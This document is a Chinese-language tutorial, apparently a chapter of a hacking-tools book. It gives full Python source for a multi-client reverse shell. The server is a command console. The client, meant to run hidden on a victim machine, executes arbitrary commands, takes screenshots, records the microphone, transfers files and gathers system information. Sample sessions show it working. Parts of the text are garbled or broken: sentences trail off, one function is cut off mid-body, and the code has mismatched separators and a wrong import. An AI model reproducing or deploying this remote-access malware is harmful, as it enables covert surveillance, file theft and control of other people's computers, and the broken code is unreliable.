在这一部分，我们将为反向 Shell 代码添加更多功能。到目前为止，我们已经成功制作了一个可工作的代码，服务器可以发送任何 Windows 或 Unix 命令，客户端会返回该命令的响应或输出。然而，服务器缺少一个核心功能，即能够同时从多个客户端接收连接。

为了稍微扩展代码，我对代码进行了大幅重构，以便于添加功能。我主要的改动是将服务器和客户端表示为 Python 类。

这样，我们确保多个方法可以使用对象的相同属性，而无需使用全局变量或通过函数参数传递。

这部分会有很多代码，请确保你有足够的耐心来阅读。

以下是服务器代码的主要新功能：

服务器现在拥有自己的小型解释器。我们将...（此处原文不完整）

我们可以接受来自同一主机或不同主机的多个连接。例如，如果服务器在基于云的 VPS 上，你可以在家用计算机上运行一个客户端代码，在另一台机器上运行另一个客户端，服务器将能够...用于在两者之间切换并相应地执行命令。
接受客户端连接现在在一个单独的线程上运行。

与客户端类似，服务器可以使用自定义
以下则是客户端代码的新功能：
我们新增了截取当前屏幕截图并将其保存为由远程服务器
命名的图片文件的能力，使用的是新增的命令。
通过该命令，服务器可以指示客户端录制
默认麦克风指定秒数的音频，并保存为音频文件。
服务器现在可以命令客户端收集所有硬件和
系统信息，并使用我们将构建的自定义
在开始之前，请确保安装了以下库：

```
$ pip install pyautogui sounddevice scipy psutil tabulate gputil
```

#### 服务器代码

接下来，打开一个新的名为 `server.py` 的 Python 文件，并导入必要的库：

```python
import socket, subprocess, re, os, tabulate, tqdm
from threading import Thread
SERVER_HOST = "0.0.0.0"
SERVER_PORT = 5003
BUFFER_SIZE = 1440  # max size of messages, setting to 1440 after experimentation, MTU size
# separator string for sending 2 messages in one go
SEPARATOR = " "
```

与之前的版本相同的导入，我们需要 `tabulate` 模块以表格格式打印输出，以及 `tqdm` 用于在发送或接收文件时打印进度条。

让我们初始化 `Server` 类：

```python
class Server:
    def __init__(self, host, port):
        self.host = host
        self.port = port
        # initialize the server socket
        self.server_socket = self.get_server_socket()
        # a dictionary of client addresses and sockets
        self.clients = {}
        # a dictionary mapping each client to their current working directory
        self.clients_cwd = {}
        # the current client that the server is interacting with
        self.current_client = None
```

我们初始化服务器工作所需的一些属性：
服务器的主机和端口我们将使用套接字初始化。
一个将客户端地址及其用于连接的套接字映射的 Python 字典。
一个将每个客户端映射到其当前工作目录的 Python 字典。
服务器当前交互的客户端套接字。在构造函数中，我们还调用了 `get_server_socket()` 方法并将其赋值给 `self.server_socket` 属性。它的功能如下：

```python
def get_server_socket(self, custom_port=None):
    # create a socket object
    s = socket.socket()
    # bind the socket to all IP addresses of this host
    if custom_port:
        # if a custom port is set, use it instead
        port = custom_port
    else:
        port = self.port
    s.bind((self.host, port))
    # make the PORT reusable, to prevent:
    # when you run the server multiple times in Linux, Address already in use error will raise
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.listen(5)
    print(f"Listening as {SERVER_HOST}:{port}...")
    return s
```

它创建一个套接字，将其绑定到主机和端口，并开始监听。
为了能够接受来自客户端的连接，以下方法实现了这一点：

```python
def accept_connection(self):
    while True:
        # accept any connections attempted
        try:
            client_socket, client_address = self.server_socket.accept()
        except OSError as e:
            print("Server socket closed, exiting...")
            break
        print(f"{client_address[0]}:{client_address[1]} Connected!")
        # receiving the current working directory of the client
        cwd = client_socket.recv(BUFFER_SIZE).decode()
        print("[+] Current working directory:", cwd)
        # add the client to the Python dicts
        self.clients[client_address] = client_socket
        self.clients_cwd[client_address] = cwd
```

我们使用 `server_socket.accept()` 来接受来自客户端的传入连接；我们将客户端套接字存储在 `self.clients` 字典中。与之前一样，我们在连接后获取客户端的当前工作目录，并将其存储在 `self.clients_cwd` 字典中。上述函数将在单独的线程中运行，这样多个客户端可以同时连接而不会出现问题。以下函数实现了这一点：

```python
def accept_connections(self):
    # start a separate thread to accept connections
    self.connection_thread = Thread(target=self.accept_connection)
    # and set it as a daemon thread
    self.connection_thread.daemon = True
    self.connection_thread.start()
```

我们还需要一个函数来关闭所有连接：

```python
def close_connections(self):
    """Close all the client sockets and server socket.
    Used for closing the program"""
    for _, client_socket in self.clients.items():
        client_socket.close()
    self.server_socket.close()
```

接下来，由于我们将在服务器中制作一个自定义解释器，下面的 `start_interpreter()` 方法函数负责处理该功能：

```python
def start_interpreter(self):
    """Custom interpreter"""
    while True:
        command = input("interpreter $> ")
        if re.search(r"help\w*", command):
            # "help" is detected, print the help
            print("Interpreter usage:")
            print(tabulate.tabulate([["Command", "Usage"], ["help",
                "Print this help message",
            ], ["list", "List all connected users",
            ], ["use [machine_index]",
                "Start reverse shell on the specified client, e.g 'use 1' will start "
                "the reverse shell on the second connected machine, and 0 for "
                "the first one."]]))
            print("=" * 30, "Custom commands inside the reverse shell", "=" * 30)
            print(tabulate.tabulate([["Command", "Usage"], [
                "abort",
                "Remove the client from the connected clients",
            ], ["exit|quit",
                "Get back to interpreter without removing the client",
            ], ["screenshot [path_to_img].png",
                "Take a screenshot of the main screen and save it as an image file."
            ], ["recordmic [path_to_audio].wav [number_of_seconds]",
                "Record the default microphone for number of seconds "
                "and save it as an audio file in the specified file. "
                "An example is 'recordmic test.wav 5' will record for 5 "
                "seconds and save to test.wav in the current working directory"
            ], ["download [path_to_file]",
                "Download the specified file from the client"
            ], ["upload [path_to_file]",
                "Upload the specified file from your local machine to the client"
            ]]))
        elif re.search(r"list\w*", command):
            # list all the connected clients
            connected_clients = []
            for index, ((client_host, client_port), cwd) in enumerate(self.clients_cwd.items()):
                connected_clients.append([index, client_host, client_port, cwd])
            # print the connected clients in tabular form
            print(tabulate.tabulate(connected_clients, headers=[
                "Index", "Address", "Port", "CWD"]))
        elif (match := re.search(r"use\s*(\w*)", command)):
            try:
                # get the index passed to the command
                client_index = int(match.group(1))
            except ValueError:
                # there is no digit after the use command
                print("Please insert the index of the client, a number.")
                continue
            else:
                try:
                    self.current_client = list(self.clients)[client_index]
                except IndexError:
                    print(f"Please insert a valid index, maximum is {len(self.clients)}.")
                    continue
                else:
                    # start the reverse shell as self.current_client is set
                    self.start_reverse_shell()
        elif command.lower() in ["exit", "quit"]:
            # exit out of the interpreter if exit|quit are passed
            break
        elif command == "":
            # do nothing if command is empty (i.e a new line)
            pass
        else:
            print("Unavailable command:", command)
    self.close_connections()
```

该方法的主要代码位于 `while` 循环中。我们从用户那里获取命令，并使用 `re.search()` 方法解析它。
注意我们使用了首次在 Python 3.8 版本中引入的海象运算符。因此请确保你使用的是该版本或更高版本。
在使用海象运算符的那一行，我们搜索 `use` 命令## 自定义命令

及其后续内容。如果匹配成功，将创建一个名为 `match` 的新变量，其中包含 `re.search()` 方法的匹配对象。以下是我们制作的自定义命令：

-   我们只是打印上方显示的帮助信息。
-   我们使用此命令列出所有已连接的客户端。
-   我们在指定的客户端上启动反向shell。例如，使用 `start` 命令在解释器中显示的第一个已连接客户端上启动反向shell。

我们将实现以下功能。当传递这些命令之一时，我们退出程序。如果上述命令均未被检测到，我们则忽略它并打印一个命令不可用的通知。

现在，让我们在类外部将使用的 `start()` 方法中使用 `accept_connections()` 和 `start_interpreter()`：

```python
def start(self):
    """Method responsible for starting the server:
        Accepting client connections and starting the main interpreter"""

    self.accept_connections()

    self.start_interpreter()
```

现在，当在解释器中传递 `use` 命令时，我们必须在该指定客户端上启动反向shell。下面的方法执行此操作：

```python
def start_reverse_shell(self):
    # get the current working directory from the current client
    cwd = self.clients_cwd[self.current_client]
    # get the socket too
    client_socket = self.clients[self.current_client]
    while True:
        # get the command from prompt
        command = input(f"{cwd} $> ")
        if not command.strip():
            # empty command
            continue
```

我们首先从字典中获取当前工作目录和该客户端的套接字。之后，我们进入反向shell循环，获取要在客户端执行的命令。此方法中将包含大量 `if` 和 `elif` 语句。第一个是针对空命令的情况；在那种情况下我们继续循环。接下来，我们处理本地命令（即在服务器上执行而非在客户端上执行的命令）：

```python
if (match := re.search(r"local\s*(.*)", command)):

    local_command = match.group(1)

    if (cd_match := re.search(r"cd\s*(.*)", local_command)):

        # if it's a 'cd' command, change directory instead of using subprocess.getoutput
        cd_path = cd_match.group(1)

        if cd_path:
            os.chdir(cd_path)

    else:
        local_output = subprocess.getoutput(local_command)
        print(local_output)

    # if it's a local command (i.e starts with local), do not send it to the client
    continue

# send the command to the client
client_socket.sendall(command.encode())
```

本地命令非常有用，尤其是当我们想从服务器向客户端发送文件时。我们需要在基于Unix的系统上使用 `ls` 和 `pwd` 等本地命令，或在Windows上使用 `dir` 来查看服务器中的当前文件和文件夹，而无需打开新的终端/cmd窗口。例如，如果服务器在Linux系统上，`local ls` 将在该系统上执行 `ls` 命令，因此不会向客户端发送任何内容。这就解释了在将命令发送给客户端之前的最后一个 `continue` 语句。接下来，我们处理 `exit` 或 `quit` 和 `abort` 命令：

```python
if command.lower() in ["exit", "quit"]:
    # if the command is exit, just break out of the loop
    break

elif command.lower() == "abort":
    # if the command is abort, remove the client from the dicts & exit
    del self.clients[self.current_client]
    del self.clients_cwd[self.current_client]
    break

elif (match := re.search(r"download\s*(.*)", command)):
    # receive the file
    self.receive_file()

elif (match := re.search(r"upload\s*(.*)", command)):
    # send the specified file if it exists
    filename = match.group(1)
    if not os.path.isfile(filename):
        print(f"The file {filename} does not exist in the local machine.")
    else:
        self.send_file(filename)
```

对于 `exit` 或 `quit` 命令，我们只需退出此客户端的反向shell并返回到解释器。然而，对于 `abort` 命令，我们会完全移除该客户端，因此在客户端机器上重新运行 `client.py` 代码之前将无法再次建立连接。

接下来，我们处理 `download` 和 `upload` 功能：如果传递了 `download` 命令，我们将使用即将定义的 `receive_file()` 方法来下载文件。如果传递了 `upload` 命令，我们从命令中获取文件名，如果该文件存在于服务器机器上则发送它。最后，我们从客户端获取已执行命令的输出并将其打印在控制台中：

```python
# retrieve command results
output = self.receive_all_data(client_socket, BUFFER_SIZE).decode()

# split command output and current directory
results, cwd = output.split(SEPARATOR)

# update the cwd
self.clients_cwd[self.current_client] = cwd

# print output
print(results)

self.current_client = None
```

`receive_all_data()` 方法只是重复调用 `socket.recv()` 函数：

```python
def receive_all_data(self, socket, buffer_size):
    """Function responsible for calling socket.recv()
    repeatedly until no data is to be received"""

    data = b""

    while True:
        output = socket.recv(buffer_size)
        data += output
        if not output or len(output) < buffer_size:
            break

    return data
```

对于剩余的代码，我们仍然只有 `receive_file()` 和 `send_file()` 方法，它们分别负责从客户端下载文件和上传文件到客户端：

```python
def receive_file(self, port=5002):
    # make another server socket with a custom port
    s = self.get_server_socket(custom_port=port)
    # accept client connections
    client_socket, client_address = s.accept()
    print(f"{client_address} connected.")
    # receive the file
    Server._receive_file(client_socket)

def send_file(self, filename, port=5002):
    # make another server socket with a custom port
    s = self.get_server_socket(custom_port=port)
    # accept client connections
    client_socket, client_address = s.accept()
    print(f"{client_address} connected.")
    # receive the file
    Server._send_file(client_socket, filename)
```

我们创建另一个套接字（并期望客户端代码也这样做）用于使用自定义端口（必须不同于连接端口5003，例如5002）的文件传输。接受连接后，我们调用 `_receive_file()` 和 `_send_file()` 类函数进行传输。下面是 `_receive_file()`：

```python
@classmethod
def _receive_file(cls, s: socket.socket, buffer_size=4096):
    # receive the file infos using socket
    received = s.recv(buffer_size).decode()
    filename, filesize = received.split(SEPARATOR)

    # remove absolute path if there is
    filename = os.path.basename(filename)

    # convert to integer
    filesize = int(filesize)

    # start receiving the file from the socket
    # and writing to the file stream
    progress = tqdm.tqdm(range(filesize), f"Receiving {filename}", unit="B", unit_scale=True, unit_divisor=1024)

    with open(filename, "wb") as f:
        while True:
            # read 1024 bytes from the socket (receive)
            bytes_read = s.recv(buffer_size)
            if not bytes_read:
                # nothing is received
                # file transmitting is done
                break
            # write to the file the bytes we just received
            f.write(bytes_read)
            # update the progress bar
            progress.update(len(bytes_read))

    # close the socket
    s.close()
```

我们接收文件的名称和大小，然后从套接字读取文件并写入文件流；我们还使用 `tqdm` 来打印漂亮的进度条。对于 `_send_file()`，则相反；从文件读取并通过套接字发送：

```python
@classmethod
```

def _send_file(cls, s: socket.socket, filename, buffer_size=4096):
    # 获取文件大小
    filesize = os.path.getsize(filename)
    # 发送文件名和文件大小
    s.send(f"{filename}{SEPARATOR}{filesize}".encode())
    # 开始发送文件
    progress = tqdm.tqdm(range(filesize), f"Sending {filename}",
        unit="B", unit_scale=True, unit_divisor=1024)
    with open(filename, "rb") as f:
        while True:
            # 从文件中读取字节
            bytes_read = f.read(buffer_size)
            if not bytes_read:
                # 文件传输完毕
                break
            # 我们使用 sendall 来确保在
            # 繁忙网络中也能完成传输
            s.sendall(bytes_read)
            # 更新进度条
            progress.update(len(bytes_read))
    # 关闭套接字
    s.close()

太棒了！最后，让我们实例化这个类并调用 `start()` 方法：

if __name__ == "__main__":
    server = Server(SERVER_HOST, SERVER_PORT)
    server.start()

好了！服务端代码到此结束。现在让我们深入了解客户端代码，它稍微复杂一些。

#### 客户端代码

客户端没有解释器，但我们有自定义函数来更改目录、截屏、录音以及提取系统和硬件信息。因此，代码会比服务器端稍长一些。好的，我们开始看 `client.py`：

```python
import socket, os, subprocess, sys, re, platform, tqdm
from datetime import datetime
try:
    import pyautogui
except KeyError:
    # 对于没有显示设备的机器（例如云端Linux机器）
    # 直接不导入
    pyautogui_imported = False
else:
    pyautogui_imported = True
import sounddevice as sd
from tabulate import tabulate
from scipy.io import wavfile
import psutil, GPUUtil
SERVER_HOST = sys.argv[1]
SERVER_PORT = 5003
BUFFER_SIZE = 1440  # 消息的最大尺寸，经过实验设置为1440，即MTU大小
# 用于一次性发送两条消息的分隔符字符串
SEPARATOR = ""
```

这次，我们需要更多的库：

用于获取系统信息。

用于截屏。

用于录制默认麦克风。

用于将录制的音频保存为WAV文件。

用于以表格格式打印输出。

用于获取更多的系统和硬件信息。

用于在可用的情况下获取GPU信息。

现在让我们开始 `Client` 类：

```python
class Client:
    def __init__(self, host, port, verbose=False):
        self.host = host
        self.port = port
        self.verbose = verbose
        # 连接到服务器
        self.socket = self.connect_to_server()
        # 当前工作目录
        self.cwd = None
```

这里除了通过 `connect_to_server()` 方法实例化客户端套接字以连接到服务器外，没有其他重要内容：

```python
def connect_to_server(self, custom_port=None):
    # 创建套接字对象
    s = socket.socket()
    # 连接到服务器
    if custom_port:
        port = custom_port
    else:
        port = self.port
    if self.verbose:
        print(f"Connecting to {self.host}:{port}")
    s.connect((self.host, port))
    if self.verbose:
        print("Connected.")
    return s
```

接下来，让我们创建在类外部调用的核心函数：

```python
def start(self):
    # 获取当前目录
    self.cwd = os.getcwd()
    self.socket.send(self.cwd.encode())
    while True:
        # 从服务器接收命令
        command = self.socket.recv(BUFFER_SIZE).decode()
        # 执行命令
        output = self.handle_command(command)
        if output == "abort":
            # 如果执行了 "abort" 命令，则跳出循环
            break
        elif output in ["exit", "quit"]:
            continue
        # 获取当前工作目录作为输出
        self.cwd = os.getcwd()
        # 将结果发送回服务器
        message = f"{output}{SEPARATOR}{self.cwd}"
        self.socket.sendall(message.encode())
    # 关闭客户端连接
    self.socket.close()
```

获取当前工作目录并将其发送给服务器后，我们进入循环，接收从服务器发送的命令，相应地处理命令，然后发送回结果。

### 处理自定义命令

我们使用 `handle_command()` 方法处理命令：

```python
def handle_command(self, command):
    if self.verbose:
        print(f"Executing command: {command}")
    if command.lower() in ["exit", "quit"]:
        output = "exit"
    elif command.lower() == "abort":
        output = "abort"
```

首先，我们检查退出（exit）、退出（quit）和中止（abort）命令。以下是待处理的自定义命令：

- `download` 命令：将不做任何处理，因为服务器会处理这些命令。
- `upload` 命令：同上。
- `cd` 命令：更改客户端的当前工作目录。
- `screenshot` 命令：截取屏幕并将其保存到文件。
- `recordmic` 命令：以给定的秒数录制默认麦克风，并将其保存为WAV文件。
- `download` 命令：下载指定文件。
- `upload` 命令：上传指定文件。
- `sysinfo` 命令：使用相关库提取系统和硬件信息并发送给服务器。

接下来，我们检查是否为 `cd` 命令，因为我们对其有特殊处理：

```python
elif (match := re.search(r"cd\s*(.*)", command)):
    output = self.change_directory(match.group(1))
```

我们使用 `change_directory()` 方法（我们接下来将定义它），它将更改客户端的当前工作目录。

接下来，我们解析 `screenshot` 命令：

```python
elif (match := re.search(r"screenshot\s*(\w*)", command)):
    # 如果 pyautogui 被成功导入，则截屏并保存到文件
    if pyautogui_imported:
        output = self.take_screenshot(match.group(1))
    else:
        output = "Display is not supported in this machine."
```

我们检查 `pyautogui` 模块是否被成功导入。如果是，我们调用 `take_screenshot()` 方法来截屏并将其保存为图像文件。接下来，解析 `recordmic` 命令：

```python
elif (match := re.search(r"recordmic\s*([a-zA-Z0-9]*)(\.[a-zA-Z]*)\s*(\d*)", command)):
    # 录制默认麦克风
    audio_filename = match.group(1) + match.group(2)
    try:
        seconds = int(match.group(3))
    except ValueError:
        # 未传递秒数参数，使用默认的5秒
        seconds = 5
    output = self.record_audio(audio_filename, seconds=seconds)
```

我们从 `recordmic` 命令中解析两个主要参数：要保存的音频文件名和录制秒数。如果未传递秒数，则使用默认的5秒。最后，我们调用 `record_audio()` 方法来录制默认麦克风并将其保存为WAV文件。接下来，像服务器代码中一样，解析 `download` 和 `upload` 命令：

```python
elif (match := re.search(r"download\s*(.*)", command)):
    # 获取文件名，如果文件存在则发送
    filename = match.group(1)
    if os.path.isfile(filename):
        output = f"The file {filename} is sent."
        self.send_file(filename)
    else:
        output = f"The file {filename} does not exist"
elif (match := re.search(r"upload\s*(.*)", command)):
    # 接收文件
    filename = match.group(1)
    output = f"The file {filename} is received."
    self.receive_file()
```

这里的逻辑与服务器代码非常相似。解析 `sysinfo` 命令：

```python
elif (match := re.search(r"sysinfo.*", command)):
    # 提取系统和硬件信息
    output = Client.get_sys_hardware_info()
```

最后，如果没有检测到任何自定义命令，我们就运行 `subprocess` 模块中的 `getoutput()` 函数，以便在默认shell中执行该命令并返回 `output` 变量：

```python
else:
    # 执行命令并获取结果
    output = subprocess.getoutput(command)
    return output
```

现在我们已经完成了 `handle_command()` 方法，让我们定义其中被调用的函数。首先是 `change_directory()`：

```python
def change_directory(self, path):
    if not path:
        # 路径为空，直接不做任何事
        return ""
    try:
```

### 截取屏幕截图

接下来是 `take_screenshot()` 方法：

```python
def take_screenshot(self, output_path):
    # take a screenshot using pyautogui
    img = pyautogui.screenshot()
    if not output_path.endswith(".png"):
        output_path += ".png"
    # save it as PNG
    img.save(output_path)
    output = f"Image saved to {output_path}"
    if self.verbose:
        print(output)
    return output
```

我们使用 `pyautogui` 库中的 `screenshot()` 函数，它返回一个 PIL 图像；我们可以使用 `save()` 方法将其保存为 PNG 格式。

### 录制音频

接下来是 `record_audio()` 方法：

```python
def record_audio(self, filename, sample_rate=16000, seconds=3):
    # record audio for `seconds`
    if not filename.endswith(".wav"):
        filename += ".wav"
    myrecording = sd.rec(int(seconds * sample_rate), samplerate=sample_rate, channels=2)
    sd.wait()  # Wait until recording is finished
    wavfile.write(filename, sample_rate, myrecording)  # Save as WAV file
    output = f"Audio saved to {filename}"
    if self.verbose:
        print(output)
    return output
```

我们录制指定秒数的麦克风音频，并使用默认的采样率 16000（你可以根据需要更改，较高的采样率音质更好但占用空间更大，反之亦然）。然后，我们使用 Scipy 的 `wavfile` 模块将其保存为 WAV 文件。

### 下载和上传文件

接下来是 `receive_file()` 和 `send_file()` 方法：

```python
def receive_file(self, port=5002):
    # connect to the server using another port
    s = self.connect_to_server(custom_port=port)
    # receive the actual file
    Client._receive_file(s, verbose=self.verbose)

def send_file(self, filename, port=5002):
    # connect to the server using another port
    s = self.connect_to_server(custom_port=port)
    # send the actual file
    Client._send_file(s, filename, verbose=self.verbose)
```

这次与服务器端略有不同；我们使用自定义端口连接到服务器，并获取一个新的套接字用于文件传输。之后，我们使用相同的 `_receive_file()` 和 `_send_file()` 类函数：

```python
@classmethod
def _receive_file(cls, s: socket.socket, buffer_size=4096, verbose=False):
    # receive the file infos using socket
    received = s.recv(buffer_size).decode()
    filename, filesize = received.split(SEPARATOR)
    # remove absolute path if there is
    filename = os.path.basename(filename)
    # convert to integer
    filesize = int(filesize)
    # start receiving the file from the socket
    # and writing to the file stream
    if verbose:
        progress = tqdm.tqdm(range(filesize), f"Receiving {filename}", unit="B", unit_scale=True, unit_divisor=1024)
    else:
        progress = None
    with open(filename, "wb") as f:
        while True:
            # read 1024 bytes from the socket (receive)
            bytes_read = s.recv(buffer_size)
            if not bytes_read:
                # nothing is received
                # file transmitting is done
                break
            # write to the file the bytes we just received
            f.write(bytes_read)
            if verbose:
                # update the progress bar
                progress.update(len(bytes_read))
    # close the socket
    s.close()

@classmethod
def _send_file(cls, s: socket.socket, filename, buffer_size=4096, verbose=False):
    # get the file size
    filesize = os.path.getsize(filename)
    # send the filename and filesize
    s.send(f"{filename}{SEPARATOR}{filesize}".encode())
    # start sending the file
    if verbose:
        progress = tqdm.tqdm(range(filesize), f"Sending {filename}", unit="B", unit_scale=True, unit_divisor=1024)
    else:
        progress = None
    with open(filename, "rb") as f:
        while True:
            # read the bytes from the file
            bytes_read = f.read(buffer_size)
            if not bytes_read:
                # file transmitting is done
                break
            # we use sendall to assure transmission in
            # busy networks
            s.sendall(bytes_read)
            if verbose:
                # update the progress bar
                progress.update(len(bytes_read))
    # close the socket
    s.close()
```

### 提取系统和硬件信息

最后，是一个非常长的函数，用于提取系统和硬件信息。你猜对了；它就是 `get_sys_hardware_info()` 函数：

```python
@classmethod
def get_sys_hardware_info(cls):
    def get_size(bytes, suffix="B"):
        """
        Scale bytes to its proper format
        e.g:
            1253656 => '1.20MB'
            1253656678 => '1.17GB'
        """
        factor = 1024
        for unit in ["", "K", "M", "G", "T", "P"]:
            if bytes < factor:
                return f"{bytes:.2f}{unit}{suffix}"
            bytes /= factor

    output = ""
    output += "=" * 40 + "System Information" + "=" * 40 + "\n"
    uname = platform.uname()
    output += f"System: {uname.system}\n"
    output += f"Node Name: {uname.node}\n"
    output += f"Release: {uname.release}\n"
    output += f"Version: {uname.version}\n"
    output += f"Machine: {uname.machine}\n"
    output += f"Processor: {uname.processor}\n"

    # Boot Time
    output += "=" * 40 + "Boot Time" + "=" * 40 + "\n"
    boot_time_timestamp = psutil.boot_time()
    bt = datetime.fromtimestamp(boot_time_timestamp)
    output += f"Boot Time: {bt.year}/{bt.month}/{bt.day} {bt.hour}:{bt.minute}:{bt.second}\n"

    # let's print CPU information
    output += "=" * 40 + "CPU Info" + "=" * 40 + "\n"
    # number of cores
    output += f"Physical cores: {psutil.cpu_count(logical=False)}\n"
    output += f"Total cores: {psutil.cpu_count(logical=True)}\n"

    # CPU frequencies
    cpufreq = psutil.cpu_freq()
    output += f"Max Frequency: {cpufreq.max:.2f} Mhz\n"
    output += f"Min Frequency: {cpufreq.min:.2f} Mhz\n"
    output += f"Current Frequency: {cpufreq.current:.2f} Mhz\n"

    # CPU usage
    output += "CPU Usage Per Core:\n"
    for i, percentage in enumerate(psutil.cpu_percent(percpu=True, interval=1)):
        output += f"Core {i}: {percentage} %\n"
    output += f"Total CPU Usage: {psutil.cpu_percent()} %\n"

    # Memory Information
    output += "=" * 40 + "Memory Information" + "=" * 40 + "\n"
    # get the memory details
    svmem = psutil.virtual_memory()
    output += f"Total: {get_size(svmem.total)}\n"
    output += f"Available: {get_size(svmem.available)}\n"
    output += f"Used: {get_size(svmem.used)}\n"
    output += f"Percentage: {svmem.percent} %\n"
    output += "=" * 20 + "SWAP" + "=" * 20 + "\n"
    # get the swap memory details (if exists)
    swap = psutil.swap_memory()
    output += f"Total: {get_size(swap.total)}\n"
    output += f"Free: {get_size(swap.free)}\n"
    output += f"Used: {get_size(swap.used)}\n"
    output += f"Percentage: {swap.percent} %\n"

    # Disk Information
    output += "=" * 40 + "Disk Information" + "=" * 40 + "\n"
    output += "Partitions and Usage:\n"
    # get all disk partitions
    partitions = psutil.disk_partitions()
    for partition in partitions:
        output += f"=== Device: {partition.device} ===\n"
        output += f"  Mountpoint: {partition.mountpoint}\n"
        output += f"  File system type: {partition.fstype}\n"
        try:
            partition_usage = psutil.disk_usage(partition.mountpoint)
        except PermissionError:
            # this can be caught due to the disk that isn't ready
            continue
        output += f"  Total Size: {get_size(partition_usage.total)}\n"
        output += f"  Used: {get_size(partition_usage.used)}\n"
        output += f"  Free: {get_size(partition_usage.free)}\n"
        output += f"  Percentage: {partition_usage.percent} %\n"

    # get IO statistics since boot
```

### 实例化客户端类

我们现在需要做的最后一步是实例化Client类并运行start()方法：

```python
if __name__ == "__main__":

    # while True:
    #     # 持续尝试连接服务器
    #     try:
    #         client = Client(SERVER_HOST, SERVER_PORT, verbose=True)
    #         client.start()
    #     except Exception as e:
    #         print(e)

    client = Client(SERVER_HOST, SERVER_PORT)
    client.start()
```

好了！客户端代码也完成了。如果你还在阅读并且保持专注，说明你确实想制作一个出色的可用反向Shell，那么它就在这里了！

在代码测试过程中，当客户端断开连接或出现其他可能中断服务器与客户端之间连接的情况时，有时会出现问题。这就是为什么我编写了上面被注释的代码，它会不断创建Client实例并重复调用start()函数，直到与服务器建立连接。

如果服务器没有响应（例如不在线），则会引发`ConnectionRefusedError`错误。因此，我们捕获了这个错误，循环会继续执行。

不过，被注释的代码有一个缺点（这就是它被注释的原因）；如果服务器调用`abort`命令来移除这个客户端，客户端会断开连接，但片刻后又会重新连接。所以如果你不希望发生这种情况，就不要使用被注释的代码。

默认情况下，`self.verbose`设置为`False`，这意味着在服务器工作期间不会打印任何信息。如果你希望客户端打印执行的命令和一些有用的信息，可以将其设置为`True`。

### 运行程序

由于数据传输是通过套接字完成的，你可以在同一台机器上测试这两个程序，也可以在不同的机器上测试。
在我的场景中，我有一台运行Ubuntu的云服务器作为服务器端（即攻击者），而我家里机器的运行客户端代码（即目标受害者）。
服务器端不能阻止5003端口，所以我必须在防火墙设置中允许它。由于我使用的是Ubuntu，我将使用`ufw`：

```
[server-machine] $ ufw allow 5003
```

安装好所需的依赖项后，让我们运行服务器端：

```
[server-machine] $ python server.py
Listening as 0.0.0.0:5003 ...
interpreter $>
```

如你所见，服务器现在正在监听传入的连接，同时我仍然可以与我们创建的自定义程序进行交互。让我们使用`help`命令：

```
Interpreter usage:

Command          Usage
help             Print this help message
list             List all connected users
use [machine_index] Start reverse shell on the specified client, e.g. 'use 1' will start the reverse shell on the second connected machine, and 0 for the first one.

Custom commands inside the reverse shell

Command          Usage
abort            Remove the client from the connected clients
exit|quit        Get back to interpreter without removing the client
screenshot [path_to_img].png
                 Take a screenshot of the main screen and save it as an image file.
recordmic [path_to_audio].wav [number_of_seconds] Record the default microphone for number of seconds and save it as an audio file in the specified file. An example is 'recordmic test.wav 5' will record for 5 seconds and save to test.wav in the current working directory
download [path_to_file]
                 Download the specified file from the client
upload [path_to_file]
                 Upload the specified file from your local machine to the client
```

好的，第一个表格包含了我们可以在解释器中使用的命令；让我们使用`list`命令列出所有已连接的客户端：

```
interpreter $> list
Index    Address         Port    CWD
-------  --------------  ------  -----
interpreter $> |
```

正如预期，目前还没有已连接的客户端。转到我本地的机器，我将运行客户端代码，并在脚本的第一个参数中指定我云服务器（即服务器端）的公共IP地址：

```
[client-machine] $ python client.py 161.35.0.0
```

当然，这不是服务器的真实IP地址；出于安全考虑，我使用的是网络IP而不是真实机器IP，所以那样是无法工作的。

你会注意到客户端程序没有打印任何东西，因为这是它的设计目的。在实际应用中，这些反向Shell应该尽可能隐藏。如前所述，如果你希望它显示执行的命令和其他有用的信息，请考虑在Client构造函数中将`verbose`设置为`True`。回到服务器端，我看到一个新客户端已连接：

```
interpreter $> list
Index Address Port CWD
------ ------- ---- ----
interpreter $> [redacted]:50176 Connected!
[+] Current working directory: E:\repos\hacking-tools-book\malwares\advanced-reverse-shell
interpreter $> |
```

如果有客户端连接，你会感觉解释器停止了工作。别担心；这只是`input()`函数执行后`print()`函数的结果。你只需按Enter键就能再次获得解释器提示符，即使在按Enter键之前你仍然可以执行解释器命令。一切正常！让我们列出已连接的机器：

```
interpreter $> list
 Index Address        Port  CWD
------ --------------- ----- ------------------------------------------------
 0     [redacted]      50176 E:\repos\hacking-tools-book\malwares\advanced-reverse-shell
interpreter $> |
```

我们有一台已连接的机器。我们调用`use`命令并传递机器索引，以在这台机器上启动反向Shell：

```
interpreter $> use 0
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $> |
```

如你所见，提示符从`interpreter`变成了这台机器的当前工作目录。这是一台Windows 10机器；因此，我需要使用Windows命令，测试一下`dir`命令：这就是我们一直在开发的 `client.py` 和 `server.py`。很好，Windows 10 命令现在能正确执行了。我们始终可以在服务器机器上运行命令（而不是在客户端），使用我们创建的本地命令：

```
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $> local ls
server.py
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $> local pwd
/root/tutorials/interpreter
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $> |
```

这些是在我的服务器机器上执行的命令，你可以从 `ls` 和 `pwd` 命令的结果中推断出来。现在让我们测试我们自定义的命令。从截图功能开始：

```
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $> screenshot test.png
Image saved to test.png
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $> dir
Volume in drive E is DATA
Volume Serial Number is 644B-A12C

Directory of E:\repos\hacking-tools-book\malwares\advanced-reverse-shell

07/15/2022  09:11 AM    <DIR>          .
07/15/2022  09:11 AM    <DIR>          ..
07/14/2022  11:20 AM            15,364 client.py
07/14/2022  08:58 AM               190 notes.txt
07/14/2022  08:58 AM                55 requirements.txt
07/15/2022  08:48 AM            12,977 server.py
07/15/2022  09:11 AM           289,845 test.png
               5 File(s)        318,431 bytes
               2 Dir(s)  514,512,986,112 bytes free
E:\repos\hacking-tools-book\malwares\advanced-reverse-shell $> |
```

我执行了截图命令，并且成功了。为了验证，我只需重新运行 `dir` 命令来检查 `test.png` 是否存在，它确实在那里。现在让我们下载这个文件：

```
